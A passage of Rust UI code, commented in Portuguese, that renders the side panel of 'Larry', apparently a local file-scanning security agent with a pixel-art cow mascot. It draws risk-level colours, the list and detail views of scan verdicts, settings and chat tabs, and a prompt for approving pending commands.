//! O desenho da barra em `Canvas` (na CPU, como o resto do shell): a peça
//! colada à borda direita com os cantos côncavos das peças do Veyron, a
//! alça, a visão normal e as três abas do painel. Cada função devolve a
//! figura e onde fica cada coisa clicável (em coordenadas do corpo da peça).

use veyron_core::Palette;

use super::super::menu::Colors;
use super::super::orb::fill_in;
use super::ajustes::Ajustes;
use super::campo::Campo;
use super::dados::{resumir, Autor, Dados, Nivel, Veredito};
use super::layout::{Alvo, Rect, ALCA_A, ALCA_L, NORMAL_L, PAINEL_L};
use super::{Aba, Foco, Larry};
use crate::ui::{ellipsize, font, rounded_rect, Canvas, Face, Font};

/// Os cantos côncavos que fundem a peça à borda.
pub const CONCAVO: i32 = 14;
/// O raio dos cantos do corpo.
const RAIO: f32 = 20.0;
/// A folga das bordas para dentro.
const PAD: i32 = 18;
/// O conteúdo rolável não passa disto (o resto fica de fora).
const CONTEUDO_MAX: i32 = 6000;
/// A alça: o corpo, a curva côncava e o traço do meio.
const ALCA_CORPO: f32 = 64.0;
const ALCA_CURVA: f32 = 7.0;

/// 2026-12-15T15:00:00Z, o "agora" dos testes.
#[cfg(test)]
pub const AGORA_TESTE: i64 = 1_797_346_800;

/// As cores da barra: as do shell e as que o Material não tem (verde e
/// amarelo com a mesma luminosidade dos papéis do tema, como na barra GTK).
#[derive(Debug, Clone, Copy)]
pub struct Cores {
    pub base: Colors,
    pub ok: [f32; 4],
    pub aviso: [f32; 4],
    pub erro: [f32; 4],
    pub contorno: [f32; 4],
    /// O tom mais fundo (o ponto ⚫).
    pub fundo: [f32; 4],
}

impl Cores {
    pub fn de(p: Option<&Palette>) -> Cores {
        let base = Colors::from_palette(p);
        let papel = |nome: &str, padrao: [f32; 4]| p.and_then(|p| p.rgba(nome)).unwrap_or(padrao);
        let b = base.background;
        let escuro = 0.299 * b[0] + 0.587 * b[1] + 0.114 * b[2] < 0.5;
        let hex = |r: u8, g: u8, bl: u8| {
            [
                f32::from(r) / 255.0,
                f32::from(g) / 255.0,
                f32::from(bl) / 255.0,
                1.0,
            ]
        };
        Cores {
            base,
            ok: if escuro {
                hex(0x9f, 0xd4, 0x9b)
            } else {
                hex(0x2f, 0x6b, 0x33)
            },
            aviso: if escuro {
                hex(0xe6, 0xc3, 0x5c)
            } else {
                hex(0x76, 0x5b, 0x00)
            },
            erro: papel("error", [1.0, 0.71, 0.67, 1.0]),
            contorno: papel("outline", [0.58, 0.56, 0.6, 1.0]),
            fundo: papel("surface_container_lowest", [0.06, 0.06, 0.08, 1.0]),
        }
    }

    pub fn nivel(&self, n: Nivel, conectado: bool) -> [f32; 4] {
        if !conectado {
            return self.contorno;
        }
        match n {
            Nivel::Verde => self.ok,
            Nivel::Amarelo => self.aviso,
            Nivel::Vermelho | Nivel::Preto => self.erro,
        }
    }
}

fn alfa(mut c: [f32; 4], a: f32) -> [f32; 4] {
    c[3] *= a;
    c
}

/// Uma vista pronta.
pub struct Vista {
    pub canvas: Canvas,
    /// Em coordenadas do corpo da peça (sem a faixa côncava de cima).
    pub alvos: Vec<(Rect, Alvo)>,
    /// Quanto o conteúdo pode rolar.
    pub rolagem_max: f64,
}

/// Quebra `texto` em linhas de até `max` px, respeitando as quebras do
/// texto; uma palavra maior que a linha é cortada no meio.
pub fn quebrar(face: &Face, texto: &str, max: i32) -> Vec<String> {
    let mut out = Vec::new();
    for paragrafo in texto.lines() {
        let mut linha = String::new();
        for palavra in paragrafo.split(' ') {
            let junto = if linha.is_empty() {
                palavra.to_string()
            } else {
                format!("{linha} {palavra}")
            };
            if face.measure(&junto) <= max {
                linha = junto;
                continue;
            }
            if !linha.is_empty() {
                out.push(std::mem::take(&mut linha));
            }
            // A palavra sozinha: corta onde não cabe mais.
            for c in palavra.chars() {
                linha.push(c);
                if face.measure(&linha) > max {
                    linha.pop();
                    out.push(std::mem::take(&mut linha));
                    linha.push(c);
                }
            }
        }
        out.push(linha);
    }
    if out.is_empty() {
        out.push(String::new());
    }
    out
}

/// "Limpo", "Suspeito"…
pub fn nome_nivel(n: Nivel) -> &'static str {
    match n {
        Nivel::Verde => "Limpo",
        Nivel::Amarelo => "Suspeito",
        Nivel::Vermelho => "Risco",
        Nivel::Preto => "Risco alto",
    }
}

/// HH:MM se for de hoje, DD/MM se não (no fuso local).
fn hora(quando: i64, agora: i64, fuso: i64) -> String {
    if quando == 0 {
        return String::new();
    }
    let local = quando + fuso;
    if local.div_euclid(86_400) == (agora + fuso).div_euclid(86_400) {
        let s = local.rem_euclid(86_400);
        format!("{:02}:{:02}", s / 3600, s % 3600 / 60)
    } else {
        let data = super::dados::rfc3339(local);
        format!("{}/{}", &data[8..10], &data[5..7])
    }
}

fn nome_provedor(n: &str) -> String {
    match n {
        "openrouter" => "OpenRouter".into(),
        "nvidia" => "NVIDIA".into(),
        "opencode" => "OpenCode".into(),
        o => o.into(),
    }
}

fn quem_fala(quem: &str) -> &'static str {
    match quem {
        "claude" => "Claude Code",
        "opencode" => "OpenCode",
        _ => "Larry",
    }
}

/// O estado do dia em palavras (o mesmo texto da barra GTK).
fn estado(d: &Dados, agora: i64, fuso: i64) -> &'static str {
    if !d.conectado {
        return "Agente parado";
    }
    match d.nivel_hoje(agora, fuso) {
        Nivel::Verde => "Tudo limpo hoje",
        Nivel::Amarelo => "Algo pede atenção",
        Nivel::Vermelho => "Risco: o Larry está vendo",
        Nivel::Preto => "Risco alto: reforço chamado",
    }
}

fn resumo(d: &Dados, agora: i64, fuso: i64) -> String {
    if !d.conectado {
        return "Inicie com: systemctl --user start larry-agente".into();
    }
    let (n, riscos) = d.hoje(agora, fuso);
    if n == 0 {
        return "Nada verificado hoje.".into();
    }
    let base = if n == 1 {
        "1 arquivo verificado hoje".to_string()
    } else {
        format!("{n} arquivos verificados hoje")
    };
    match riscos {
        0 => format!("{base}."),
        1 => format!("{base}, 1 com risco."),
        r => format!("{base}, {r} com risco."),
    }
}

/// Uma folha de desenho com a fonte, as cores e os alvos.
struct Folha<'a> {
    c: Canvas,
    f: &'static Font,
    k: &'a Cores,
    alvos: Vec<(Rect, Alvo)>,
    /// Onde o corpo começa no canvas (a faixa côncava fica acima).
    topo: i32,
}

impl<'a> Folha<'a> {
    fn nova(w: i32, h: i32, topo: i32, f: &'static Font, k: &'a Cores) -> Folha<'a> {
        Folha {
            c: Canvas::new(w, h),
            f,
            k,
            alvos: Vec::new(),
            topo,
        }
    }

    fn corpo(&self) -> &'static Face {
        &self.f.faces[0]
    }

    fn rotulo(&self) -> &'static Face {
        self.f.label()
    }

    fn titulo(&self) -> &'static Face {
        &self.f.faces[self.f.faces.len() - 1]
    }

    /// Texto com o topo da linha em `y` (coordenadas do corpo).
    fn texto(&mut self, face: &Face, s: &str, x: i32, y: i32, cor: [f32; 4]) {
        let base = self.topo + y + face.ascent;
        self.c.text(face, s, x, base, cor, self.f.coverage);
    }

    fn caixa(&mut self, x: i32, y: i32, w: i32, h: i32, raio: f32, cor: [f32; 4]) {
        let (x0, y0) = (x as f32, (self.topo + y) as f32);
        let (x1, y1) = (x0 + w as f32, y0 + h as f32);
        fill_in(&mut self.c, (x0, y0, x1, y1), cor, |px, py| {
            0.5 - rounded_rect(px, py, x0, y0, x1, y1, raio)
        });
    }

    /// Só o contorno de uma caixa.
    #[allow(clippy::too_many_arguments)]
    fn borda(&mut self, x: i32, y: i32, w: i32, h: i32, raio: f32, espessura: f32, cor: [f32; 4]) {
        let (x0, y0) = (x as f32, (self.topo + y) as f32);
        let (x1, y1) = (x0 + w as f32, y0 + h as f32);
        fill_in(&mut self.c, (x0, y0, x1, y1), cor, |px, py| {
            let d = rounded_rect(px, py, x0, y0, x1, y1, raio);
            (0.5 - d).min(d + espessura + 0.5)
        });
    }

    fn ponto(&mut self, cx: i32, cy: i32, r: f32, cor: [f32; 4]) {
        self.c.disc(cx as f32, (self.topo + cy) as f32, r, cor);
    }

    fn alvo(&mut self, x: i32, y: i32, w: i32, h: i32, a: Alvo) {
        self.alvos.push((
            Rect::new(f64::from(x), f64::from(y), f64::from(w), f64::from(h)),
            a,
        ));
    }

    /// Texto centrado numa caixa.
    #[allow(clippy::too_many_arguments)]
    fn centrado(&mut self, face: &Face, s: &str, x: i32, y: i32, w: i32, h: i32, cor: [f32; 4]) {
        let s = ellipsize(face, s, w - 16);
        let tx = x + (w - face.measure(&s)) / 2;
        let ty = y + (h - face.line_height) / 2;
        self.texto(face, &s, tx, ty, cor);
    }

    #[allow(clippy::too_many_arguments)]
    fn botao(
        &mut self,
        x: i32,
        y: i32,
        w: i32,
        h: i32,
        rotulo: &str,
        fundo: [f32; 4],
        cor: [f32; 4],
        a: Alvo,
    ) {
        self.caixa(x, y, w, h, h as f32 / 2.0, fundo);
        let face = self.rotulo();
        self.centrado(face, rotulo, x, y, w, h, cor);
        self.alvo(x, y, w, h, a);
    }

    /// O ✕ de fechar, 28×28.
    fn fechar(&mut self, x: i32, y: i32) {
        let k = self.k.base;
        self.ponto(x + 14, y + 14, 14.0, k.track);
        self.c
            .cross((x + 14) as f32, (self.topo + y + 14) as f32, 4.5, k.text);
        self.alvo(x, y, 28, 28, Alvo::Fechar);
    }

    /// Um interruptor 40×22.
    fn interruptor(&mut self, x: i32, y: i32, ligado: bool, a: Alvo) {
        let k = self.k.base;
        let (fundo, bolinha, bx) = if ligado {
            (k.accent, k.on_accent, x + 29)
        } else {
            (k.track, self.k.contorno, x + 11)
        };
        self.caixa(x, y, 40, 22, 11.0, fundo);
        if !ligado {
            self.borda(x, y, 40, 22, 11.0, 1.2, self.k.contorno);
        }
        self.ponto(bx, y + 11, if ligado { 7.5 } else { 6.0 }, bolinha);
        self.alvo(x - 6, y - 6, 52, 34, a);
    }

    /// Parágrafo quebrado; devolve a altura.
    fn paragrafo(&mut self, face: &Face, s: &str, x: i32, y: i32, w: i32, cor: [f32; 4]) -> i32 {
        let linhas = quebrar(face, s, w);
        for (i, l) in linhas.iter().enumerate() {
            self.texto(face, l, x, y + i as i32 * face.line_height, cor);
        }
        linhas.len() as i32 * face.line_height
    }

    /// Parágrafo centrado; devolve a altura.
    fn paragrafo_centrado(
        &mut self,
        face: &Face,
        s: &str,
        x: i32,
        y: i32,
        w: i32,
        cor: [f32; 4],
    ) -> i32 {
        let linhas = quebrar(face, s, w);
        for (i, l) in linhas.iter().enumerate() {
            let lx = x + (w - face.measure(l)) / 2;
            self.texto(face, l, lx, y + i as i32 * face.line_height, cor);
        }
        linhas.len() as i32 * face.line_height
    }

    /// Um campo de texto 36 px de alto; mostra o fim quando não cabe.
    #[allow(clippy::too_many_arguments)]
    fn campo(&mut self, x: i32, y: i32, w: i32, campo: &Campo, vazio: &str, focado: bool, a: Alvo) {
        let k = self.k.base;
        self.caixa(x, y, w, 36, 12.0, k.track);
        if focado {
            self.borda(x, y, w, 36, 12.0, 1.6, k.accent);
        }
        let face = self.corpo();
        let dentro = w - 24;
        let ty = y + (36 - face.line_height) / 2;
        let visivel: Vec<char> = campo.visivel().chars().collect();
        if visivel.is_empty() {
            let vazio = ellipsize(face, vazio, dentro);
            self.texto(face, &vazio, x + 12, ty, k.muted);
        } else {
            // Começa onde o cursor ainda aparece.
            let cursor = campo.cursor().min(visivel.len());
            let mut inicio = 0;
            while inicio < cursor
                && face.measure(&visivel[inicio..cursor].iter().collect::<String>()) > dentro - 4
            {
                inicio += 1;
            }
            let mut fim = visivel.len();
            while fim > cursor
                && face.measure(&visivel[inicio..fim].iter().collect::<String>()) > dentro
            {
                fim -= 1;
            }
            let trecho: String = visivel[inicio..fim].iter().collect();
            if campo.tudo() {
                let largura = face.measure(&trecho);
                self.caixa(
                    x + 10,
                    ty,
                    largura + 4,
                    face.line_height,
                    4.0,
                    alfa(k.accent, 0.35),
                );
            }
            self.texto(face, &trecho, x + 12, ty, k.text);
            if focado {
                let cx = x + 12 + face.measure(&visivel[inicio..cursor].iter().collect::<String>());
                self.caixa(cx, ty + 1, 2, face.line_height - 2, 1.0, k.accent);
            }
        }
        if focado && visivel.is_empty() {
            self.caixa(x + 12, ty + 1, 2, face.line_height - 2, 1.0, k.accent);
        }
        self.alvo(x, y, w, 36, a);
    }

    /// Rótulo de seção.
    fn secao(&mut self, s: &str, x: i32, y: i32) -> i32 {
        let face = self.rotulo();
        let k = self.k.base;
        self.texto(face, s, x, y, k.muted);
        face.line_height + 8
    }
}

/// A cabeça do Larry em pixel art (a mesma matriz da TUI, malhada).
const VACA: [&str; 18] = [
    "..hh........",
    "...hhh......",
    "....hhoooooo",
    "kkk.owwwwwww",
    "kkkkwwwwwwww",
    ".kkkowwwwwww",
    "....owweewww",
    "....owwsewww",
    "....owwwwwww",
    "....owwppppp",
    "...owppppppp",
    "...owpnnpppp",
    "...opppppppp",
    "....oppppppp",
    ".....ooooooo",
    "........rrrr",
    "..........bb",
    "...........b",
];

/// As manchas (linha, coluna) na metade espelhada.
const MANCHAS: &[(usize, usize)] = &[
    (3, 14),
    (3, 15),
    (3, 16),
    (4, 13),
    (4, 14),
    (4, 15),
    (4, 16),
    (4, 17),
    (5, 14),
    (5, 15),
    (5, 16),
    (8, 5),
    (8, 6),
    (9, 5),
    (9, 6),
    (2, 10),
    (3, 9),
    (3, 10),
];

/// A vaca 24×18 pixels, cada um `escala` px, com o canto em (x, y).
fn vaca(fl: &mut Folha, x: i32, y: i32, escala: i32) {
    let rgb = |r: u8, g: u8, b: u8| {
        [
            f32::from(r) / 255.0,
            f32::from(g) / 255.0,
            f32::from(b) / 255.0,
            1.0,
        ]
    };
    for (lin, metade) in VACA.iter().enumerate() {
        let mut linha: Vec<char> = metade.chars().collect();
        let espelho: Vec<char> = linha.iter().rev().copied().collect();
        linha.extend(espelho);
        for &(l, c) in MANCHAS {
            if l == lin && linha.get(c) == Some(&'w') {
                linha[c] = 'k';
            }
        }
        for (col, ch) in linha.iter().enumerate() {
            let cor = match ch {
                'w' => rgb(246, 242, 234),
                'o' => rgb(196, 190, 180),
                'k' => rgb(34, 34, 40),
                'p' => rgb(246, 162, 182),
                'n' => rgb(156, 74, 96),
                'h' => rgb(232, 220, 190),
                'e' => rgb(18, 18, 22),
                's' => rgb(255, 255, 255),
                'r' => fl.k.base.accent,
                'b' => fl.k.aviso,
                _ => continue,
            };
            let (px, py) = (x + col as i32 * escala, fl.topo + y + lin as i32 * escala);
            for dy in 0..escala {
                for dx in 0..escala {
                    fl.c.blend(px + dx, py + dy, cor, 1.0);
                }
            }
        }
    }
}

/// A peça vazia: o corpo `w`×`h` colado à borda direita, com os côncavos
/// em cima e embaixo junto à borda. O canvas tem `h + 2·CONCAVO` de alto.
pub fn peca(w: i32, h: i32, k: &Cores) -> Canvas {
    let mut c = Canvas::new(w, h + 2 * CONCAVO);
    let f = CONCAVO as f32;
    let (x1, y0, y1) = (w as f32, f, f + h as f32);
    let (lw, lh) = (c.width as f32, c.height as f32);
    fill_in(&mut c, (0.0, 0.0, lw, lh), k.base.background, |px, py| {
        // O corpo; os cantos da direita ficam fora do canvas (retos).
        let mut q = 0.5 - rounded_rect(px, py, 0.0, y0, x1 + RAIO, y1, RAIO);
        if px > x1 - f && py < y0 {
            q = q.max((px - (x1 - f)).hypot(py - (y0 - f)) - f + 0.5);
        }
        if px > x1 - f && py > y1 {
            q = q.max((px - (x1 - f)).hypot(py - (y1 + f)) - f + 0.5);
        }
        q
    });
    c
}

/// A alça: uma pecinha colada à direita do canvas (`ALCA_L` × `ALCA_A`),
/// `largura` px para fora, com o traço da cor do nível no meio.
pub fn alca(k: &Cores, nivel: Nivel, conectado: bool, largura: f64, pulso: f32) -> Canvas {
    let mut c = Canvas::new(ALCA_L as i32, ALCA_A as i32);
    let larg = largura as f32;
    if larg < 0.3 {
        return c;
    }
    let w = c.width as f32;
    let (x0, y0, y1) = (w - larg, ALCA_CURVA, ALCA_CURVA + ALCA_CORPO);
    let raio = (larg / 2.0).min(ALCA_CORPO / 2.0);
    let curva = ALCA_CURVA.min(larg + 3.0);
    let h = c.height as f32;
    fill_in(&mut c, (0.0, 0.0, w, h), k.base.background, |px, py| {
        let mut q = 0.5 - rounded_rect(px, py, x0, y0, w + raio, y1, raio);
        if px > w - curva && py < y0 && py > y0 - curva {
            q = q.max((px - (w - curva)).hypot(py - (y0 - curva)) - curva + 0.5);
        }
        if px > w - curva && py > y1 && py < y1 + curva {
            q = q.max((px - (w - curva)).hypot(py - (y1 + curva)) - curva + 0.5);
        }
        q
    });
    let traco = alfa(k.nivel(nivel, conectado), pulso.clamp(0.0, 1.0));
    let tl = 2.0_f32.min(larg - 2.0).max(0.0);
    if tl > 0.0 {
        let th = ALCA_CORPO * 0.45;
        let tx = x0 + (larg - tl) / 2.0;
        let ty = (h - th) / 2.0;
        fill_in(
            &mut c,
            (tx - 1.0, ty - 1.0, tx + tl + 1.0, ty + th + 1.0),
            traco,
            |px, py| 0.5 - rounded_rect(px, py, tx, ty, tx + tl, ty + th, tl / 2.0),
        );
    }
    c
}

/// A cabeça comum: a vaca, "Larry", o estado e o ✕. Devolve onde acaba.
fn cabecalho(fl: &mut Folha, l: &Larry, agora: i64, largura: i32) -> i32 {
    let k = fl.k.base;
    vaca(fl, PAD, 16, 2);
    let titulo = fl.titulo();
    let corpo = fl.corpo();
    let x = PAD + 48 + 12;
    fl.texto(titulo, "Larry", x, 18, k.text);
    let cor =
        fl.k.nivel(l.dados.nivel_hoje(agora, l.fuso), l.dados.conectado);
    let y = 18 + titulo.line_height + 2;
    fl.ponto(x + 4, y + corpo.line_height / 2, 4.0, cor);
    // O estado pode quebrar em duas linhas na visão estreita.
    let linhas = quebrar(
        corpo,
        estado(&l.dados, agora, l.fuso),
        largura - x - 14 - PAD - 34,
    );
    for (i, linha) in linhas.iter().take(2).enumerate() {
        let linha = if i == 1 && linhas.len() > 2 {
            ellipsize(corpo, &format!("{linha}…"), largura)
        } else {
            linha.clone()
        };
        fl.texto(
            corpo,
            &linha,
            x + 14,
            y + i as i32 * corpo.line_height,
            k.muted,
        );
    }
    fl.fechar(largura - PAD - 28, 18);
    let fim = y + linhas.len().min(2) as i32 * corpo.line_height;
    (16 + 36).max(fim) + 14
}

/// A visão normal: estado, resumo, últimas verificações, "Abrir painel".
pub fn normal(l: &Larry, k: &Cores, agora: i64) -> Vista {
    let Some(f) = font() else {
        return Vista {
            canvas: peca(NORMAL_L as i32, 200, k),
            alvos: Vec::new(),
            rolagem_max: 0.0,
        };
    };
    let w = NORMAL_L as i32;
    let d = &l.dados;
    // Desenha numa folha alta e corta na altura usada.
    let mut fl = Folha::nova(w, 900, 0, f, k);
    let c = k.base;
    let mut y = cabecalho(&mut fl, l, agora, w);
    let corpo = fl.corpo();
    let rotulo = fl.rotulo();
    y += fl.paragrafo(
        corpo,
        &resumo(d, agora, l.fuso),
        PAD,
        y,
        w - 2 * PAD,
        c.text,
    ) + 4;
    if d.conectado {
        let modelo = match &d.modelo {
            Some((m, _)) if !m.starts_with("sem ") => format!("Modelo: {m}"),
            _ => "Sem modelo grátis agora. Ponha uma chave em Config.".into(),
        };
        let pensando = matches!(d.modelo, Some((_, true)));
        let espaco = w - 2 * PAD - if pensando { 92 } else { 0 };
        let m = ellipsize(corpo, &modelo, espaco);
        fl.texto(corpo, &m, PAD, y, c.muted);
        if pensando {
            fl.texto(
                corpo,
                "pensando…",
                w - PAD - corpo.measure("pensando…"),
                y,
                c.accent,
            );
        }
        y += corpo.line_height;
    }
    y += 14;
    let n = d.pendentes.len();
    if n > 0 {
        let txt = if n == 1 {
            "1 comando espera seu sim".to_string()
        } else {
            format!("{n} comandos esperam seu sim")
        };
        fl.botao(
            PAD,
            y,
            w - 2 * PAD,
            34,
            &txt,
            c.danger,
            c.on_danger,
            Alvo::Aba(Aba::Chat),
        );
        y += 34 + 16;
    }
    y += fl.secao("Últimas verificações", PAD, y);
    if d.vereditos.is_empty() {
        fl.texto(corpo, "Nenhuma verificação ainda.", PAD, y + 4, c.muted);
        y += corpo.line_height + 12;
    }
    for (i, v) in d.vereditos.iter().take(5).enumerate() {
        linha_veredito(
            &mut fl,
            v,
            i,
            PAD - 8,
            y,
            w - 2 * PAD + 16,
            38,
            false,
            agora,
            l.fuso,
        );
        y += 38;
    }
    y += 14;
    fl.botao(
        PAD,
        y,
        w - 2 * PAD,
        38,
        "Abrir painel",
        c.track,
        c.text,
        Alvo::AbrirPainel,
    );
    let _ = rotulo;
    y += 38 + PAD;
    // A peça na altura do conteúdo, com o conteúdo por cima.
    let h = y;
    let mut canvas = peca(w, h, k);
    colar(&mut canvas, &fl.c, 0, 0, 0, CONCAVO, w, h);
    Vista {
        canvas,
        alvos: fl.alvos,
        rolagem_max: 0.0,
    }
}

/// Uma linha da lista: o ponto do nível, o nome, a hora (e, dupla, o nível
/// e a nota embaixo).
#[allow(clippy::too_many_arguments)]
fn linha_veredito(
    fl: &mut Folha,
    v: &Veredito,
    i: usize,
    x: i32,
    y: i32,
    w: i32,
    h: i32,
    dupla: bool,
    agora: i64,
    fuso: i64,
) {
    let c = fl.k.base;
    let corpo = fl.corpo();
    let rotulo = fl.rotulo();
    let cor = fl.k.nivel(v.nivel, true);
    let meio = y + h / 2;
    if v.nivel == Nivel::Preto {
        fl.ponto(x + 14, meio, 5.5, fl.k.erro);
        fl.ponto(x + 14, meio, 3.5, fl.k.fundo);
    } else {
        fl.ponto(x + 14, meio, 4.5, cor);
    }
    let hr = hora(v.quando, agora, fuso);
    let hw = corpo.measure(&hr);
    fl.texto(
        corpo,
        &hr,
        x + w - 10 - hw,
        meio - corpo.line_height / 2,
        c.muted,
    );
    let espaco = w - 28 - hw - 22;
    let nome = ellipsize(rotulo, &v.nome, espaco);
    if dupla {
        let topo = meio - (rotulo.line_height + corpo.line_height) / 2;
        fl.texto(rotulo, &nome, x + 28, topo, c.text);
        let mut sub = format!("{} · {}/100", nome_nivel(v.nivel), v.score);
        if v.recusado {
            sub += " · bloqueado";
        }
        fl.texto(
            corpo,
            &ellipsize(corpo, &sub, espaco),
            x + 28,
            topo + rotulo.line_height,
            c.muted,
        );
    } else {
        fl.texto(rotulo, &nome, x + 28, meio - rotulo.line_height / 2, c.text);
    }
    fl.alvo(x, y, w, h, Alvo::Linha(i));
}

/// `src` (de `sx`,`sy`, `w`×`h`) por cima de `dst` em (`dx`,`dy`).
#[allow(clippy::too_many_arguments)]
fn colar(dst: &mut Canvas, src: &Canvas, sx: i32, sy: i32, dx: i32, dy: i32, w: i32, h: i32) {
    for y in 0..h {
        let (ys, yd) = (sy + y, dy + y);
        if ys < 0 || ys >= src.height || yd < 0 || yd >= dst.height {
            continue;
        }
        for x in 0..w {
            let (xs, xd) = (sx + x, dx + x);
            if xs < 0 || xs >= src.width || xd < 0 || xd >= dst.width {
                continue;
            }
            let i = ((ys * src.width + xs) * 4) as usize;
            let a = src.pixels[i + 3];
            if a == 0 {
                continue;
            }
            let j = ((yd * dst.width + xd) * 4) as usize;
            let resto = 255 - u16::from(a);
            for canal in 0..4 {
                let baixo = u16::from(dst.pixels[j + canal]);
                dst.pixels[j + canal] =
                    (u16::from(src.pixels[i + canal]) + baixo * resto / 255).min(255) as u8;
            }
        }
    }
}

/// A área rolável do painel: começa embaixo das abas.
const PAINEL_TOPO: i32 = 116;
/// A barra do campo do chat, embaixo.
const BARRA_CHAT: i32 = 60;

/// O conteúdo rolável de uma aba, desenhado inteiro (largura do painel).
pub fn conteudo(l: &Larry, k: &Cores, agora: i64) -> Vista {
    let Some(f) = font() else {
        return Vista {
            canvas: Canvas::new(1, 1),
            alvos: Vec::new(),
            rolagem_max: 0.0,
        };
    };
    let w = PAINEL_L as i32;
    let mut fl = Folha::nova(w, CONTEUDO_MAX, 0, f, k);
    let altura = match (l.aba, l.detalhe) {
        (Aba::Processos, Some(i)) => detalhe(&mut fl, l, i, agora),
        (Aba::Processos, None) => lista(&mut fl, l, agora),
        (Aba::Chat, _) => chat(&mut fl, l),
        (Aba::Config, _) => config(&mut fl, l),
    };
    let altura = altura.clamp(1, CONTEUDO_MAX);
    let mut canvas = Canvas::new(w, altura);
    colar(&mut canvas, &fl.c, 0, 0, 0, 0, w, altura);
    Vista {
        canvas,
        alvos: fl.alvos,
        rolagem_max: 0.0,
    }
}

#[cfg(test)]
/// O painel inteiro com `altura` de corpo.
pub fn painel(l: &Larry, k: &Cores, agora: i64, altura: i32) -> Vista {
    let c = conteudo(l, k, agora);
    painel_com(l, k, agora, altura, &c)
}

/// O painel com um conteúdo já desenhado (rolar não redesenha o conteúdo).
pub fn painel_com(l: &Larry, k: &Cores, agora: i64, altura: i32, cont: &Vista) -> Vista {
    let w = PAINEL_L as i32;
    let Some(f) = font() else {
        return Vista {
            canvas: peca(w, altura, k),
            alvos: Vec::new(),
            rolagem_max: 0.0,
        };
    };
    let mut fl = Folha::nova(w, altura + 2 * CONCAVO, CONCAVO, f, k);
    fl.c = peca(w, altura, k);
    let c = k.base;
    cabecalho(&mut fl, l, agora, w);
    // As abas.
    let (ay, ah) = (66, 34);
    let aw = (w - 2 * PAD) / 3;
    fl.caixa(PAD, ay, aw * 3, ah, ah as f32 / 2.0, c.track);
    for (i, (aba, nome)) in [
        (Aba::Processos, "Processos"),
        (Aba::Chat, "Chat"),
        (Aba::Config, "Config"),
    ]
    .into_iter()
    .enumerate()
    {
        let x = PAD + i as i32 * aw;
        let rotulo = fl.rotulo();
        if l.aba == aba {
            fl.caixa(
                x + 3,
                ay + 3,
                aw - 6,
                ah - 6,
                (ah - 6) as f32 / 2.0,
                c.accent,
            );
            fl.centrado(rotulo, nome, x, ay, aw, ah, c.on_accent);
        } else {
            fl.centrado(rotulo, nome, x, ay, aw, ah, c.muted);
        }
        fl.alvo(x, ay, aw, ah, Alvo::Aba(aba));
    }
    // A área rolável.
    let baixo = if l.aba == Aba::Chat { BARRA_CHAT } else { 8 };
    let visivel = (altura - PAINEL_TOPO - baixo).max(0);
    let max = (cont.canvas.height - visivel).max(0);
    let rolagem = (l.rolagem.round() as i32).clamp(0, max);
    colar(
        &mut fl.c,
        &cont.canvas,
        0,
        rolagem,
        0,
        CONCAVO + PAINEL_TOPO,
        w,
        visivel,
    );
    for (r, a) in &cont.alvos {
        let y = r.y - f64::from(rolagem);
        // Só o que aparece inteiro na área é clicável.
        if y >= 0.0 && y + r.h <= f64::from(visivel) {
            fl.alvos.push((
                r.mais(0.0, f64::from(PAINEL_TOPO) - f64::from(rolagem)),
                a.clone(),
            ));
        }
    }
    // Uma sombra fina onde o conteúdo some ao rolar.
    if rolagem > 0 {
        fl.caixa(PAD, PAINEL_TOPO, w - 2 * PAD, 1, 0.0, alfa(c.border, 0.8));
    }
    if l.aba == Aba::Chat {
        let y = altura - BARRA_CHAT + 10;
        let focado = l.foco == Some(Foco::Chat);
        fl.campo(
            PAD,
            y,
            w - 2 * PAD - 96,
            &l.campo_chat,
            "Mensagem para o Larry",
            focado,
            Alvo::CampoChat,
        );
        fl.botao(
            w - PAD - 88,
            y,
            88,
            36,
            "Enviar",
            c.accent,
            c.on_accent,
            Alvo::Enviar,
        );
    }
    Vista {
        canvas: fl.c,
        alvos: fl.alvos,
        rolagem_max: f64::from(max),
    }
}

fn lista(fl: &mut Folha, l: &Larry, agora: i64) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let corpo = fl.corpo();
    let d = &l.dados;
    if d.vereditos.is_empty() {
        let msg = if d.conectado {
            "Nada verificado. Use larry scan ou larry run."
        } else {
            "O agente está parado. Inicie com: systemctl --user start larry-agente"
        };
        return 8 + fl.paragrafo_centrado(corpo, msg, PAD + 12, 8, w - 2 * PAD - 24, c.muted) + 8;
    }
    let mut y = 4;
    for (i, v) in d.vereditos.iter().take(100).enumerate() {
        linha_veredito(
            fl,
            v,
            i,
            PAD - 8,
            y,
            w - 2 * PAD + 16,
            50,
            true,
            agora,
            l.fuso,
        );
        y += 50;
    }
    y + 8
}

fn detalhe(fl: &mut Folha, l: &Larry, i: usize, agora: i64) -> i32 {
    let c = fl.k.base;
    let w = fl.c.width;
    let corpo = fl.corpo();
    let rotulo = fl.rotulo();
    let titulo = fl.titulo();
    let Some(v) = l.dados.vereditos.get(i) else {
        return lista(fl, l, agora);
    };
    let largura = w - 2 * PAD;
    let mut y = 2;
    let voltar = "Voltar à lista";
    fl.texto(rotulo, voltar, PAD, y + 4, c.accent);
    fl.alvo(
        PAD - 6,
        y,
        rotulo.measure(voltar) + 12,
        rotulo.line_height + 8,
        Alvo::Voltar,
    );
    y += rotulo.line_height + 16;
    y += fl.paragrafo(titulo, &v.nome, PAD, y, largura, c.text) + 2;
    y += fl.paragrafo(corpo, &v.caminho, PAD, y, largura, c.muted) + 14;
    // Nível e nota.
    let cor = fl.k.nivel(v.nivel, true);
    fl.ponto(PAD + 5, y + rotulo.line_height / 2, 5.0, cor);
    fl.texto(rotulo, nome_nivel(v.nivel), PAD + 18, y, c.text);
    let nota = format!("{}/100", v.score);
    fl.texto(corpo, &nota, w - PAD - corpo.measure(&nota), y, c.muted);
    y += rotulo.line_height + 8;
    fl.caixa(PAD, y, largura, 6, 3.0, c.track);
    let cheio = (largura * v.score.min(100) as i32 / 100).max(6);
    fl.caixa(PAD, y, cheio, 6, 3.0, cor);
    y += 6 + 10;
    let mut meta = format!("larry {} · {}", v.origem, hora(v.quando, agora, l.fuso));
    if v.recusado {
        meta += " · execução bloqueada";
    }
    fl.texto(corpo, &meta, PAD, y, c.muted);
    y += corpo.line_height + 20;
    let secao = if v.achados.is_empty() {
        "Nada relevante encontrado"
    } else {
        "O que o Larry achou"
    };
    y += fl.secao(secao, PAD, y);
    for a in &v.achados {
        // Mede antes para saber a altura do cartão.
        let dentro = largura - 28;
        let chip_w = if a.severidade.is_empty() {
            0
        } else {
            corpo.measure(&a.severidade) + 16
        };
